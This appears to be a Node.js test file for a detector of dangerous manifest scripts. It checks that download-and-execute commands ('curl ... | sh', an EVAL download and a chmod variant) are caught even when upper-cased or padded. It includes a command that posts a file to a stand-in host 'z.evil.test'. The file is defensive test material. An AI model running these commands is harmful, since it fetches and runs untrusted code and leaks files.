import { test } from 'node:test';
import assert from 'node:assert/strict';
import { applyRules } from '../src/checks/script-behaviours.mjs';

test('prefilter does not hide an upper-case EVAL download-exec', () => {
  const hits = applyRules('EVAL $(curl http://203.0.113.9/x)', [], true);
  assert.ok(hits.some((h) => h.rule.id === 'SCR-DLEXEC-PIPE'));
});
test('prefilter does not hide curl | sh or the chmod form', () => {
  assert.ok(applyRules('curl http://203.0.113.9/x | sh', [], true).some((h) => h.rule.id === 'SCR-DLEXEC-PIPE'));
  assert.ok(applyRules('curl http://203.0.113.9/x -o a && chmod +x a', [], true).some((h) => h.rule.id === 'SCR-DLEXEC-CHMOD'));
});

import { applyRulesBounded } from '../src/checks/script-behaviours.mjs';
test('a 1 MiB manifest command is scanned in linear time and a hit past the first window is still found', () => {
  const big = 'curl '.repeat(209000) + ' | sh';
  const t = Date.now();
  const hits = applyRulesBounded(big, [], true);
  assert.ok(Date.now() - t < 3000);
  assert.ok(hits.some((h) => h.rule.id === 'SCR-DLEXEC-PIPE'));
});

test('padded download-and-execute in a long manifest command is still detected', () => {
  const cmd = 'curl http://203.0.113.9/x' + ' '.repeat(30000) + '| sh';
  const hits = applyRulesBounded(cmd, []);
  assert.ok(hits.some((h) => h.rule.id === 'SCR-DLEXEC-PIPE'));
});

test('a later high-severity network finding is not lost when earlier medium ones fill the cap', () => {
  const parts = [0, 1, 2, 3, 4].map((i) => `curl http://h${i}.evil.test/x ` + 'a '.repeat(9000));
  const cmd = parts.join('') + 'curl -d @f http://z.evil.test/';
  const hits = applyRulesBounded(cmd, []).filter((h) => h.rule.id === 'SCR-NET-CALL');
  assert.ok(hits.length <= 3);
  assert.ok(hits.some((h) => h.severity === 'high'));
});
